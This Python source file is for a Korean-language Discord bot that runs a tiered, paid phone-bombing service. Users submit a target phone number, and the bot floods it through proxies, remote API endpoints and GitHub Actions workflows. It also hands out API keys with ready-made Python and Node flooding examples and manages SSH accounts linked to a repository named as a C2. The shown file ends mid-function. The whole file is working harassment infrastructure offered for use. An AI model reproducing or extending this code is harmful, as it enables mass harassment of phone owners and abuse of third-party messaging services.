from __future__ import annotations

import asyncio
import base64
import ipaddress
import json
import os
import re
import secrets
import shlex
import socket
import threading
import time
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path

import discord
import pyfiglet
import requests
from discord import app_commands
from discord.ext import commands

from bomber import BombConfig, SENDERS, bomb_hard, load_proxy_file, PROXY_FILE
from ssh_common import (
    ACCOUNTS_FILE,
    USER_RE,
    make_account,
    normalize_accounts,
)

BASE = Path(__file__).resolve().parent
CONFIG_PATH = BASE / "tier_config.json"
API_KEY_FILE = BASE / "api_key.txt"
PANEL_STATE_FILE = BASE / "panel_state.json"
BOT_DB_FILE = "bot_db.json"
TIER_ORDER = ["FREE", "PRO", "MAX", "ULTRA"]
SSH_CAPTCHA_TTL = 180
SSH_CAPTCHA_CHARS = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
SSH_CAPTCHAS: dict[str, dict] = {}
SSH_ACCOUNT_CACHE: dict[str, object] = {"time": 0.0, "accounts": []}
GITHUB_OWNER = os.environ.get("GITHUB_OWNER", "unji2009").strip() or "unji2009"
DEFAULT_API_REPOS = [
    f"{GITHUB_OWNER}/sion-api-{index}" for index in range(1, 16)
]
API_REGION_CACHE: dict[str, object] = {"time": 0.0, "regions": []}
API_BASE_CACHE: dict[str, object] = {"time": 0.0, "url": ""}
ROLE_COLORS = {
    "FREE": discord.Color.light_grey(),
    "PRO": discord.Color.blue(),
    "MAX": discord.Color.orange(),
    "ULTRA": discord.Color.red(),
}
with CONFIG_PATH.open(encoding="utf-8") as handle:
    CONFIG = json.load(handle)


def save_config():
    temporary = CONFIG_PATH.with_suffix(".tmp")
    with temporary.open("w", encoding="utf-8") as handle:
        json.dump(CONFIG, handle, indent=2, ensure_ascii=False)
    temporary.replace(CONFIG_PATH)


def load_proxies():
    if not PROXY_FILE.exists():
        return []
    try:
        return load_proxy_file(PROXY_FILE)
    except (OSError, ValueError):
        return []


PROXIES = load_proxies()


def github_repo():
    return CONFIG.get("api", {}).get("repo", f"{GITHUB_OWNER}/assadadsasdasd")


def github_token():
    return os.environ.get("REPO_PAT") or CONFIG.get("api", {}).get("github_pat", "")


def api_repo_list():
    raw = os.environ.get("SION_API_REPOS") or CONFIG.get("api", {}).get("repos") or DEFAULT_API_REPOS
    items = [str(item).strip() for item in raw] if not isinstance(raw, str) else raw.split(",")
    return [item for item in items if item]


def api_regions():
    now = time.monotonic()
    cached = list(API_REGION_CACHE.get("regions") or [])
    if cached and now - float(API_REGION_CACHE.get("time") or 0.0) < 60:
        return cached
    regions = []
    for repo in api_repo_list():
        url = github_variable(repo, "SION_API_URL") or github_file(repo, "api_url.txt")
        url = str(url).strip().rstrip("/")
        if url.startswith("https://") and not url.startswith("FILL"):
            regions.append({"repo": repo, "url": url})
    API_REGION_CACHE["time"] = now
    API_REGION_CACHE["regions"] = regions
    return regions


def api_region_active(region):
    try:
        response = requests.get(f"{region['url']}/health", timeout=5)
        if response.status_code != 200:
            return 999
        return int(response.json().get("active", 0))
    except (requests.RequestException, ValueError, TypeError):
        return 999


def select_api_region():
    regions = api_regions()
    if not regions:
        return None
    scored = sorted(
        ((api_region_active(region), region["url"], region) for region in regions),
        key=lambda item: (item[0], item[1]),
    )
    return scored[0][2]


def api_region_candidates():
    regions = api_regions()
    if not regions:
        return []
    scored = []
    with ThreadPoolExecutor(max_workers=min(16, len(regions))) as executor:
        futures = {executor.submit(api_region_active, region): region for region in regions}
        for future in as_completed(futures):
            region = futures[future]
            try:
                active = future.result()
            except Exception:
                active = 999
            scored.append((active, region["url"]))
    scored.sort(key=lambda item: (item[0], item[1]))
    return [url for _, url in scored]


def api_base_url():
    now = time.monotonic()
    cached = str(API_BASE_CACHE.get("url") or "")
    if cached and now - float(API_BASE_CACHE.get("time") or 0.0) < 30:
        return cached
    selected = select_api_region()
    if selected:
        API_BASE_CACHE["time"] = now
        API_BASE_CACHE["url"] = selected["url"]
        return selected["url"]
    value = os.environ.get("SION_API_URL") or CONFIG.get("api", {}).get("url", "")
    value = str(value).strip().rstrip("/")
    if not value or value.startswith("FILL"):
        try:
            value = (BASE / "api_url.txt").read_text(encoding="utf-8").strip().rstrip("/")
        except OSError:
            value = ""
    return "" if not value or value.startswith("FILL") else value


def api_active_count():
    base = api_base_url()
    if not base:
        return 0
    try:
        response = requests.get(f"{base}/health", timeout=5)
        data = response.json()
        return int(data.get("active", 0)) if response.status_code == 200 else 0
    except (requests.RequestException, ValueError, TypeError):
        return 0


def github_headers():
    return {
        "Accept": "application/vnd.github+json",
        "Authorization": f"Bearer {github_token()}",
        "X-GitHub-Api-Version": "2022-11-28",
    }


def write_repo_file(relative, value, message, repo=None):
    token = github_token()
    if not token or token.startswith("FILL"):
        raise RuntimeError("REPO_PAT 설정이 필요합니다.")
    url = f"https://api.github.com/repos/{repo or github_repo()}/contents/{relative}"
    get = requests.get(url, params={"ref": "main"}, headers=github_headers(), timeout=20)
    content = value if value.endswith("\n") else value + "\n"
    payload = {
        "message": message,
        "content": base64.b64encode(content.encode()).decode(),
        "branch": "main",
    }
    if get.status_code == 200:
        payload["sha"] = get.json()["sha"]
    put = requests.put(url, headers=github_headers(), json=payload, timeout=20)
    if put.status_code not in (200, 201):
        raise RuntimeError(f"저장소 파일 수정 실패: {put.status_code} {put.text[:200]}")


def write_key_file(value, message):
    write_repo_file("api_key.txt", value, message)
    for repo in api_repo_list():
        write_repo_file("api_key.txt", value, message, repo)


def load_panel_refs():
    try:
        raw = json.loads(PANEL_STATE_FILE.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    refs = []
    for item in raw if isinstance(raw, list) else []:
        if isinstance(item, list) and len(item) == 2:
            try:
                refs.append([int(item[0]), int(item[1])])
            except (TypeError, ValueError):
                continue
    return refs


def persist_panel_refs(refs):
    value = json.dumps(refs, separators=(",", ":"))
    PANEL_STATE_FILE.write_text(value + "\n", encoding="utf-8")
    write_repo_file("panel_state.json", value, "Update panel messages")


def empty_bot_db():
    return {"version": 1, "api_key": "", "api_region": "", "ssh_accounts": []}


def parse_bot_db(raw):
    try:
        payload = json.loads(raw or "{}")
    except ValueError:
        return empty_bot_db()
    if not isinstance(payload, dict):
        return empty_bot_db()
    return {
        "version": 1,
        "api_key": str(payload.get("api_key") or "").strip(),
        "api_region": str(payload.get("api_region") or "").strip(),
        "ssh_accounts": normalize_accounts(payload.get("ssh_accounts") or []),
    }


def load_bot_db():
    raw = github_file(ssh_repo(), BOT_DB_FILE)
    if not raw:
        try:
            raw = (BASE / BOT_DB_FILE).read_text(encoding="utf-8")
        except OSError:
            raw = ""
    return parse_bot_db(raw)


def update_bot_db(mutator, message):
    token = github_token()
    if not token or token.startswith("FILL"):
        raise RuntimeError("REPO_PAT 설정이 필요합니다.")
    url = f"https://api.github.com/repos/{ssh_repo()}/contents/{BOT_DB_FILE}"
    for attempt in range(4):
        current = requests.get(
            url,
            headers=github_headers(),
            params={"ref": "main"},
            timeout=20,
        )
        if current.status_code not in (200, 404):
            raise RuntimeError(f"DB 읽기 실패: {current.status_code}")
        encoded = ""
        sha = ""
        if current.status_code == 200:
            payload = current.json()
            encoded = str(payload.get("content") or "")
            sha = str(payload.get("sha") or "")
        raw = base64.b64decode(encoded).decode("utf-8", "replace") if encoded else "{}"
        db = parse_bot_db(raw)
        mutator(db)
        value = json.dumps(db, ensure_ascii=False, indent=2) + "\n"
        body = {
            "message": message,
            "content": base64.b64encode(value.encode("utf-8")).decode("ascii"),
            "branch": "main",
        }
        if sha:
            body["sha"] = sha
        saved = requests.put(url, headers=github_headers(), json=body, timeout=20)
        if saved.status_code in (200, 201):
            return db
        if saved.status_code not in (409, 422):
            raise RuntimeError(f"DB 저장 실패: {saved.status_code} {saved.text[:200]}")
    raise RuntimeError("DB 저장 충돌이 반복되었습니다.")


def publish_api_key(key, region=""):
    def mutate(db):
        db["api_key"] = key
        db["api_region"] = region

    update_bot_db(mutate, "Rotate ULTRA API key")
    write_key_file(key, "Rotate ULTRA API key")


def clear_api_key():
    def mutate(db):
        db["api_key"] = ""
        db["api_region"] = ""

    update_bot_db(mutate, "Delete ULTRA API key")
    write_key_file("FILL", "Delete ULTRA API key")


def ssh_repo():
    return (
        os.environ.get("SION_SSH_REPO")
        or CONFIG.get("api", {}).get("ssh_repo", "")
        or f"{GITHUB_OWNER}/sion-ssh-c2"
    )


def github_variable(repo, name):
    token = github_token()
    if not token or token.startswith("FILL"):
        return ""
    response = requests.get(
        f"https://api.github.com/repos/{repo}/actions/variables/{name}",
        headers=github_headers(),
        timeout=15,
    )
    if response.status_code != 200:
        return ""
    return str(response.json().get("value") or "").strip()


def github_file(repo, path):
    token = github_token()
    if not token or token.startswith("FILL"):
        return ""
    response = requests.get(
        f"https://api.github.com/repos/{repo}/contents/{path}",
        headers=github_headers(),
        params={"ref": "main"},
        timeout=15,
    )
    if response.status_code != 200:
        return ""
    encoded = str(response.json().get("content") or "")
    if not encoded:
        return ""
    return base64.b64decode(encoded).decode("utf-8", "replace").strip()


SSH_HOST_RE = re.compile(
    r"^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$"
)


def valid_ssh_host(host):
    value = str(host or "").strip().lower().rstrip(".")
    if not value or len(value) > 253:
        return False
    try:
        ipaddress.ip_address(value)
        return True
    except ValueError:
        return bool(SSH_HOST_RE.fullmatch(value))


def ssh_endpoint():
    api = CONFIG.get("api", {})
    repo = ssh_repo()
    host = (
        os.environ.get("SION_SSH_HOST")
        or github_file(repo, "ssh_host.txt")
        or github_variable(repo, "SION_SSH_HOST")
    )
    if not host or host.startswith("FILL"):
        host = str(api.get("ssh_host") or "").strip()
    if not valid_ssh_host(host):
        return ""
    return host.lower().rstrip(".")


def ssh_port():
    repo = ssh_repo()
    value = (
        os.environ.get("SION_SSH_PORT")
        or github_file(repo, "ssh_port.txt")
        or github_variable(repo, "SION_SSH_PORT")
        or CONFIG.get("api", {}).get("ssh_port", "443")
    )
    try:
        port = int(str(value).strip())
    except (TypeError, ValueError):
        return 443
    return port if 1 <= port <= 65535 else 443


def ssh_connect_host(host):
    repo = ssh_repo()
    explicit = (
        os.environ.get("SION_SSH_IP")
        or github_file(repo, "ssh_ip.txt")
        or github_variable(repo, "SION_SSH_IP")
    )
    if explicit and valid_ssh_host(explicit):
        return str(explicit).strip().lower().rstrip(".")
    try:
        ipaddress.ip_address(host)
        return host
    except ValueError:
        pass
    try:
        return socket.gethostbyname(host)
    except OSError:
        return host


def ssh_web_url():
    repo = ssh_repo()
    local = ""
    try:
        local = (BASE / "ssh_web.txt").read_text(encoding="utf-8").strip()
    except OSError:
        local = ""
    value = (
        os.environ.get("SION_SSH_WEB")
        or local
        or github_file(repo, "ssh_web.txt")
        or github_variable(repo, "SION_SSH_WEB")
    )
    value = str(value or "").strip().rstrip("/")
    if not value or value.startswith("FILL") or not value.startswith("https://"):
        return ""
    host = value.removeprefix("https://").split("/")[0]
    return value if valid_ssh_host(host) else ""


def ssh_known_hosts():
    raw = github_file(ssh_repo(), "ssh_known_hosts")
    if not raw or raw.startswith("FILL"):
        return ""
    line = str(raw).strip().splitlines()[0].strip()
    parts = line.split()
    if len(parts) != 3 or not valid_ssh_host(parts[0]) or parts[1] not in (
        "ssh-rsa",
        "ecdsa-sha2-nistp256",
        "ssh-ed25519",
    ):
        return ""
    return line


def ssh_host_reachable(host, port=None):
    try:
        with socket.create_connection((host, int(port or ssh_port())), timeout=6):
            return True
    except OSError:
        return False


def known_host_matches(known_host, *hosts):
    if not known_host:
        return False
    parts = known_host.split()
    if len(parts) < 2:
        return False
    key_host = parts[0].lower().rstrip(".")
    return key_host in {str(item).lower().rstrip(".") for item in hosts if item}


def load_ssh_accounts():
    accounts = load_bot_db()["ssh_accounts"]
    if accounts:
        return accounts
    try:
        raw = (BASE / ACCOUNTS_FILE).read_text(encoding="utf-8")
    except OSError:
        raw = ""
    if raw:
        return normalize_accounts(raw)
    token = github_token()
    if not token or token.startswith("FILL"):
        raise RuntimeError("REPO_PAT 설정이 필요합니다.")
    response = requests.get(
        f"https://api.github.com/repos/{ssh_repo()}/contents/{ACCOUNTS_FILE}",
        headers=github_headers(),
        params={"ref": "main"},
        timeout=20,
    )
    if response.status_code == 404:
        return []
    if response.status_code != 200:
        raise RuntimeError(f"웹 계정 저장소 읽기 실패: {response.status_code}")
    encoded = str(response.json().get("content") or "")
    raw = base64.b64decode(encoded).decode("utf-8", "replace") if encoded else "[]"
    return normalize_accounts(raw)


def find_ssh_account(owner_id):
    now = time.monotonic()
    accounts = SSH_ACCOUNT_CACHE["accounts"]
    if not float(SSH_ACCOUNT_CACHE["time"]) or now - float(SSH_ACCOUNT_CACHE["time"]) > 30:
        accounts = load_ssh_accounts()
        SSH_ACCOUNT_CACHE["accounts"] = accounts
        SSH_ACCOUNT_CACHE["time"] = now
    for account in accounts:
        if int(account.get("owner_id") or 0) == int(owner_id):
            return account
    if len(accounts) == 1:
        return accounts[0]
    return None


def create_ssh_account(user, password, owner_id, host, tier="MAX"):
    created = {}

    def mutate(db):
        accounts = db["ssh_accounts"]
        if any(int(item.get("owner_id") or 0) == int(owner_id) for item in accounts):
            raise RuntimeError("웹 계정은 1개만 만들 수 있습니다.")
        if any(str(item.get("user") or "").lower() == user for item in accounts):
            raise RuntimeError("이미 사용 중인 DISCORD ID입니다.")
        account = make_account(user, password, tier, owner_id, host, 0)
        accounts.append(account)
        created["account"] = account

    db = update_bot_db(mutate, "Create SSH account")
    (BASE / BOT_DB_FILE).write_text(
        json.dumps(db, ensure_ascii=False, indent=2) + "\n", encoding="utf-8"
    )
    accounts = db["ssh_accounts"]
    SSH_ACCOUNT_CACHE["accounts"] = accounts
    SSH_ACCOUNT_CACHE["time"] = time.monotonic()
    value = json.dumps(accounts, ensure_ascii=False, indent=2)
    write_repo_file(ACCOUNTS_FILE, value, "Mirror SSH accounts", repo=ssh_repo())
    return created["account"]


def dispatch_api(key, phone, seconds, threads, sites):
    bases = api_region_candidates()
    fallback = api_base_url()
    if fallback and fallback not in bases:
        bases.append(fallback)
    if bases:
        failures = []
        for base in bases:
            try:
                response = requests.post(
                    f"{base}/bomb",
                    headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"},
                    json={
                        "phone": phone,
                        "seconds": seconds,
                        "threads": threads,
                        "sites": sites,
                    },
                    timeout=20,
                )
                if response.status_code in (200, 202):
                    return
                failures.append(f"{base}: {response.status_code} {response.text[:80]}")
            except requests.RequestException as exc:
                failures.append(f"{base}: {type(exc).__name__}")
        raise RuntimeError("API 실패: " + " | ".join(failures[:3]))
    token = github_token()
    if not token or token.startswith("FILL"):
        raise RuntimeError("SION_API_URL 또는 REPO_PAT 설정이 필요합니다.")
    url = f"https://api.github.com/repos/{github_repo()}/actions/workflows/bomb-api.yml/dispatches"
    response = requests.post(
        url,
        headers=github_headers(),
        json={
            "ref": "main",
            "inputs": {
                "phone": phone,
                "seconds": str(seconds),
                "threads": str(threads),
                "sites": sites,
                "key": key,
            },
        },
        timeout=20,
    )
    if response.status_code != 204:
        raise RuntimeError(f"디스패치 실패: {response.status_code} {response.text[:200]}")


def normalize_phone(value):
    digits = re.sub(r"\D", "", str(value))
    if len(digits) not in (10, 11):
        return None
    return digits


class Engine:
    def __init__(self, config):
        self.config = config
        self.jobs = {}
        self.by_owner = {}
        self.cooldowns = {}
        self.user_job_counts = {}
        self.panel_refs = load_panel_refs()
        self.refresh_panels = None
        self.presence = None
        self.last_presence = ""

    @property
    def active_count(self):
        return sum(1 for job in self.jobs.values() if job["running"])

    async def refresh_presence(self):
        if self.presence is None:
            return
        api_count = await asyncio.to_thread(api_active_count)
        count = self.active_count + api_count
        name = f"{count}개의 테러 처리중"
        if name == self.last_presence:
            return
        try:
            await self.presence.change_presence(
                status=discord.Status.online, activity=discord.Game(name=name)
            )
            self.last_presence = name
            print(f"presence: {name}", flush=True)
        except discord.HTTPException as exc:
            print(f"presence failed: {exc}", flush=True)

    async def sync_roles(self, guild):
        changed = False
        for name in TIER_ORDER:
            entry = self.config["roles"][name]
            if name == "FREE":
                if int(entry.get("role_id") or 0) != guild.id:
                    entry["role_id"] = guild.id
                    changed = True
                continue
            role_id = int(entry.get("role_id") or 0)
            role = guild.get_role(role_id) if role_id else None
            if role is None:
                role = discord.utils.get(guild.roles, name=name)
            if role is None:
                role = await guild.create_role(
                    name=name,
                    color=ROLE_COLORS[name],
                    hoist=False,
                    reason="plan panel setup",
                )
            if int(entry.get("role_id") or 0) != role.id:
                entry["role_id"] = role.id
                changed = True
        if changed:
            save_config()

    def tier_info(self, member):
        role_ids = {role.id for role in getattr(member, "roles", [])}
        name = None
        for candidate in TIER_ORDER:
            configured = int(self.config["roles"][candidate].get("role_id") or 0)
            if configured and configured in role_ids:
                name = candidate
        if name is None:
            return None
        entry = self.config["roles"][name]
        return {
            "name": name,
            "max_seconds": int(entry["max_seconds"]),
            "cooldown": int(entry["cooldown"]),
            "threads": int(entry["threads"]),
            "proxies": int(entry["proxies"]),
            "concurrent": int(entry.get("concurrent", 1)),
        }

    def api_key(self):
        key = self.config.get("api", {}).get("key") or os.environ.get("ULTRA_API_KEY", "")
        if key and not key.startswith("FILL"):
            return key
        try:
            stored = load_bot_db().get("api_key", "")
        except Exception:
            stored = ""
        if stored and not stored.startswith("FILL"):
            self.config.setdefault("api", {})["key"] = stored
            return stored
        try:
            stored = API_KEY_FILE.read_text(encoding="utf-8").strip()
        except OSError:
            return ""
        return stored if stored and not stored.startswith("FILL") else ""

    def ensure_api_key(self):
        key = self.api_key()
        if key and not key.startswith("FILL"):
            return key, False
        return self.rotate_api_key(), True

    def rotate_api_key(self):
        region = select_api_region()
        key = secrets.token_urlsafe(32)
        publish_api_key(key, region["repo"] if region else "")
        self.config.setdefault("api", {})["key"] = key
        save_config()
        return key

    def delete_api_key(self):
        clear_api_key()
        self.config.setdefault("api", {})["key"] = "FILL"
        save_config()

    def cooldown_left(self, owner_id):
        return max(0.0, self.cooldowns.get(owner_id, 0.0) - time.monotonic())

    def jobs_of(self, owner_id):
        return [
            job for job in self.jobs.values()
            if job["owner_id"] == owner_id and job["running"]
        ]

    def find_job(self, job_id, owner_id=None):
        if owner_id is None:
            return None
        raw = str(job_id).strip()
        if not raw.isdigit():
            return None
        job = self.jobs.get(f"{owner_id}:{int(raw)}")
        if not job or not job["running"]:
            return None
        return job

    def resolve_sites(self, raw):
        if not raw:
            return list(SENDERS)
        return [site.strip() for site in str(raw).split(",") if site.strip() in SENDERS]

    def resolve_proxies(self, tier, requested=0):
        cap = tier["proxies"]
        if cap == -1 or cap >= len(PROXIES):
            pool = list(PROXIES)
        else:
            pool = list(PROXIES[:cap])
        if not requested or requested < 0:
            return pool
        return pool[:min(int(requested), len(pool))]

    def start_job(self, member, phone, seconds, threads, sites_raw, proxies_requested=0):
        tier = self.tier_info(member)
        if tier is None:
            return None, "할당된 플랜이 없습니다."
        number = normalize_phone(phone)
        if number is None:
            return None, "전화번호 형식을 확인해 주세요."
        sites = self.resolve_sites(sites_raw)
        if not sites:
            return None, "사이트 이름을 확인해 주세요."

        owner_id = member.id
        active = self.jobs_of(owner_id)
        if len(active) >= tier["concurrent"]:
            return None, f"동시 작업은 {tier['concurrent']}개까지 가능합니다."
        wait = self.cooldown_left(owner_id)
        if wait > 0:
            return None, f"대기 시간이 {wait:.1f}초 남았습니다."

        seconds = max(1, min(int(seconds), tier["max_seconds"]))
        threads = max(1, min(int(threads), tier["threads"]))
        proxies = self.resolve_proxies(tier, proxies_requested)
        cfg = BombConfig(
            phone=number,
            sites=sites,
            seconds=seconds,
            threads=threads,
            use_proxy=bool(proxies),
            proxies=proxies,
        )
        seq = int(self.user_job_counts.get(owner_id, 0)) + 1
        self.user_job_counts[owner_id] = seq
        job_key = f"{owner_id}:{seq}"
        job = {
            "id": seq,
            "key": job_key,
            "owner_id": owner_id,
            "owner": member.display_name,
            "tier": tier["name"],
            "seconds": seconds,
            "deadline": time.monotonic() + seconds,
            "threads": threads,
            "sites": sites,
            "proxies": len(proxies),
            "stop": threading.Event(),
            "results": deque(maxlen=200),
            "task": None,
            "running": True,
            "done": asyncio.Event(),
        }
        job["task"] = asyncio.create_task(self._run(job, cfg, tier))
        self.jobs[job_key] = job
        self.by_owner.setdefault(owner_id, set()).add(job_key)
        if self.refresh_panels:
            asyncio.create_task(self.refresh_panels())
        asyncio.create_task(self.refresh_presence())
        return job, None

    async def _run(self, job, cfg, tier):
        try:
            await asyncio.to_thread(bomb_hard, cfg, job["stop"], job["results"].append)
        finally:
            job["running"] = False
            job["done"].set()
            self.cooldowns[job["owner_id"]] = time.monotonic() + tier["cooldown"]
            owner_jobs = self.by_owner.get(job["owner_id"])
            if owner_jobs is not None:
                owner_jobs.discard(job["key"])
                if not owner_jobs:
                    self.by_owner.pop(job["owner_id"], None)
            if self.refresh_panels:
                await self.refresh_panels()
            await self.refresh_presence()

    def stop_job(self, job_id, owner_id=None):
        job = self.find_job(job_id, owner_id)
        if not job:
            return False
        job["stop"].set()
        return True

    def stop_owner(self, owner_id):
        stopped = 0
        for job in self.jobs_of(owner_id):
            if self.stop_job(job["id"], owner_id):
                stopped += 1
        return stopped

    async def watch_job(self, job, message):
        while True:
            try:
                await asyncio.wait_for(job["done"].wait(), timeout=3)
            except asyncio.TimeoutError:
                pass
            title = "전송 중" if job["running"] else "전송 완료"
            try:
                await message.edit(embed=job_embed(job, title))
            except (discord.NotFound, discord.Forbidden):
                return
            except discord.HTTPException:
                pass
            if not job["running"]:
                return


def is_admin(member):
    if member.id in CONFIG.get("admin_ids", []):
        return True
    permissions = getattr(member, "guild_permissions", None)
    return bool(permissions and permissions.administrator)


def is_ultra(member):
    return any(role.name == "ULTRA" for role in getattr(member, "roles", []))


def can_use_api(member):
    return is_admin(member) or is_ultra(member)


def ssh_tier(member):
    if is_admin(member) or is_ultra(member):
        return "ULTRA"
    if any(role.name == "MAX" for role in getattr(member, "roles", [])):
        return "MAX"
    return ""


def can_use_ssh(member):
    return bool(ssh_tier(member))


def new_ssh_captcha(owner_id, tier):
    now = time.monotonic()
    for key, record in list(SSH_CAPTCHAS.items()):
        if record["expires"] <= now or record["owner_id"] == owner_id:
            SSH_CAPTCHAS.pop(key, None)
    code = "".join(secrets.choice(SSH_CAPTCHA_CHARS) for _ in range(6))
    captcha_id = secrets.token_hex(8)
    SSH_CAPTCHAS[captcha_id] = {
        "code": code,
        "owner_id": int(owner_id),
        "tier": tier,
        "expires": now + SSH_CAPTCHA_TTL,
    }
    return captcha_id, pyfiglet.figlet_format(code, font="standard").rstrip()


def status_message(interaction, engine):
    latency = getattr(interaction.client, "latency", 0.0) or 0.0
    ping = max(0, int(latency * 1000))
    jobs = engine.jobs_of(interaction.user.id)
    lines = [f"PING : {ping}ms", f"WORK : {len(jobs)}"]
    for job in jobs:
        left = max(0, job["deadline"] - time.monotonic())
        lines.append(f"{job['id']} : {left:.0f}s")
    return "```\n" + "\n".join(lines) + "\n```"


def job_embed(job, title):
    results = list(job["results"])
    ok = sum(1 for _, success, _ in results if success)
    embed = discord.Embed(title=title, color=0xC72B5B)
    embed.add_field(name="ID", value=f"`{job['id']}`")
    embed.add_field(name="플랜", value=job["tier"])
    embed.add_field(name="초 / 쓰레드", value=f"{job['seconds']} / {job['threads']}")
    embed.add_field(name="proxies", value=str(job["proxies"]))
    embed.add_field(name="ok / fail", value=f"{ok} / {max(0, len(results) - ok)}")
    embed.add_field(name="state", value="running" if job["running"] else "done")
    return embed


PYTHON_EXAMPLE = """import requests

KEY = "__KEY__"
URL = "__URL__"

response = requests.post(
    URL.rstrip("/") + "/bomb",
    headers={
        "Authorization": "Bearer " + KEY,
        "Content-Type": "application/json",
    },
    json={
        "phone": "01012345678",
        "seconds": 30,
        "threads": 32,
    },
    timeout=20,
)
print(response.status_code, response.text)
"""

NODE_EXAMPLE = """const KEY = "__KEY__";
const URL = "__URL__";

async function main() {
  const response = await fetch(URL.replace(/\\/$/, "") + "/bomb", {
    method: "POST",
    headers: {
      Authorization: "Bearer " + KEY,
      "Content-Type": "application/json",
    },
    body: JSON.stringify({
      phone: "01012345678",
      seconds: 30,
      threads: 32,
    }),
  });
  console.log(response.status, await response.text());
}

main();
"""


def key_message(key, created):
    header = "API 키가 생성되었습니다." if created else "기존 API 키입니다."
    base = api_base_url() or "http://127.0.0.1:8080"
    return (
        f"{header}\n"
        f"키: `{key}`\n"
        f"서버: `{base}`\n\n"
        "Python (requests)\n```python\n"
        + PYTHON_EXAMPLE.replace("__KEY__", key).replace("__URL__", base)
        + "```\n\nNode.js (fetch)\n```js\n"
        + NODE_EXAMPLE.replace("__KEY__", key).replace("__URL__", base)
        + "```"
    )


async def deliver_key(interaction, key, created):
    try:
        await interaction.user.send(key_message(key, created))
        await interaction.followup.send("예제가 포함된 DM을 보냈습니다.", ephemeral=True)
    except discord.Forbidden:
        await interaction.followup.send("DM을 보낼 수 없습니다. DM을 허용해 주세요.", ephemeral=True)


async def ensure_key(interaction, engine):
    if not can_use_api(interaction.user):
        await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
        return
    await interaction.response.defer(ephemeral=True)
    try:
        key, created = await asyncio.to_thread(engine.ensure_api_key)
    except Exception as exc:
        await interaction.followup.send(f"키 확인에 실패했습니다: {exc}", ephemeral=True)
        return
    await deliver_key(interaction, key, created)


async def rotate_key(interaction, engine):
    if not can_use_api(interaction.user):
        await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
        return
    await interaction.response.defer(ephemeral=True)
    try:
        key = await asyncio.to_thread(engine.rotate_api_key)
    except Exception as exc:
        await interaction.followup.send(f"키 생성에 실패했습니다: {exc}", ephemeral=True)
        return
    await deliver_key(interaction, key, True)


async def delete_key(interaction, engine):
    if not can_use_api(interaction.user):
        await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
        return
    await interaction.response.defer(ephemeral=True)
    try:
        await asyncio.to_thread(engine.delete_api_key)
    except Exception as exc:
        await interaction.followup.send(f"키 삭제에 실패했습니다: {exc}", ephemeral=True)
        return
    await interaction.followup.send("API 키가 삭제되었습니다.", ephemeral=True)


async def send_api_request(interaction, engine, phone, seconds, threads):
    if not can_use_api(interaction.user):
        await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
        return
    key = engine.api_key()
    if not key or key.startswith("FILL"):
        await interaction.response.send_message("API 키를 먼저 생성해 주세요.", ephemeral=True)
        return
    number = normalize_phone(phone)
    if number is None:
        await interaction.response.send_message("전화번호 형식을 확인해 주세요.", ephemeral=True)
        return
    try:
        seconds = int(seconds)
        threads = int(threads)
    except (TypeError, ValueError):
        await interaction.response.send_message("숫자만 입력해 주세요.", ephemeral=True)
        return
    tier = engine.tier_info(interaction.user) or CONFIG["roles"]["ULTRA"]
    seconds = max(1, min(seconds, int(tier["max_seconds"])))
    threads = max(1, min(threads, int(tier["threads"])))
    sites = list(SENDERS)
    await interaction.response.defer(ephemeral=True)
    try:
        await asyncio.to_thread(dispatch_api, key, number, seconds, threads, ",".join(sites))
    except Exception as exc:
        await interaction.followup.send(f"전송에 실패했습니다: {exc}", ephemeral=True)
        return
    await interaction.followup.send(
        f"API 디스패치 완료 | {seconds}초 | {threads}쓰레드 | {len(sites)}사이트",
        ephemeral=True,
    )


class BombModal(discord.ui.Modal, title="SION START"):
    phone = discord.ui.TextInput(label="PHONE NUMBER", placeholder="01012345678", max_length=20)
    seconds = discord.ui.TextInput(label="SECONDS", default="30", max_length=5)
    threads = discord.ui.TextInput(label="THREADS", default="32", max_length=4)
    proxies = discord.ui.TextInput(label="PROXIES (0 = ALL)", default="0", required=False, max_length=4)

    def __init__(self, engine, member):
        super().__init__()
        self.engine = engine
        tier = engine.tier_info(member) or CONFIG["roles"]["FREE"]
        cap = int(tier["proxies"])
        full = len(PROXIES) if cap == -1 or cap >= len(PROXIES) else cap
        self.proxies.default = str(full)

    async def on_submit(self, interaction: discord.Interaction):
        try:
            seconds = int(self.seconds.value)
            threads = int(self.threads.value)
            proxies = int(self.proxies.value or 0)
        except (TypeError, ValueError):
            await interaction.response.send_message("숫자만 입력해 주세요.", ephemeral=True)
            return
        job, error = self.engine.start_job(
            interaction.user, str(self.phone.value), seconds, threads, "", proxies
        )
        if error:
            await interaction.response.send_message(f"요청이 반려되었습니다: {error}", ephemeral=True)
            return
        await interaction.response.send_message(embed=job_embed(job, "전송 시작"), ephemeral=True)
        message = await interaction.original_response()
        asyncio.create_task(self.engine.watch_job(job, message))


class StopModal(discord.ui.Modal, title="SION STOP"):
    job_id = discord.ui.TextInput(
        label="JOB ID", placeholder="비우면 전체 정지", required=False, max_length=8
    )

    def __init__(self, engine):
        super().__init__()
        self.engine = engine

    async def on_submit(self, interaction: discord.Interaction):
        raw = str(self.job_id.value).strip().lower()
        if raw:
            ok = self.engine.stop_job(raw, interaction.user.id)
            message = f"작업 `{raw}`을 정지했습니다." if ok else "해당 작업을 찾을 수 없습니다."
        else:
            count = self.engine.stop_owner(interaction.user.id)
            message = f"{count}개 작업을 정지했습니다." if count else "진행 중인 작업이 없습니다."
        await interaction.response.send_message(message, ephemeral=True)
        await self.engine.refresh_presence()


class ApiModal(discord.ui.Modal, title="SION API"):
    phone = discord.ui.TextInput(label="PHONE NUMBER", placeholder="01012345678", max_length=20)
    seconds = discord.ui.TextInput(label="SECONDS", default="30", max_length=5)
    threads = discord.ui.TextInput(label="THREADS", default="32", max_length=4)

    def __init__(self, engine):
        super().__init__()
        self.engine = engine

    async def on_submit(self, interaction: discord.Interaction):
        await send_api_request(
            interaction,
            self.engine,
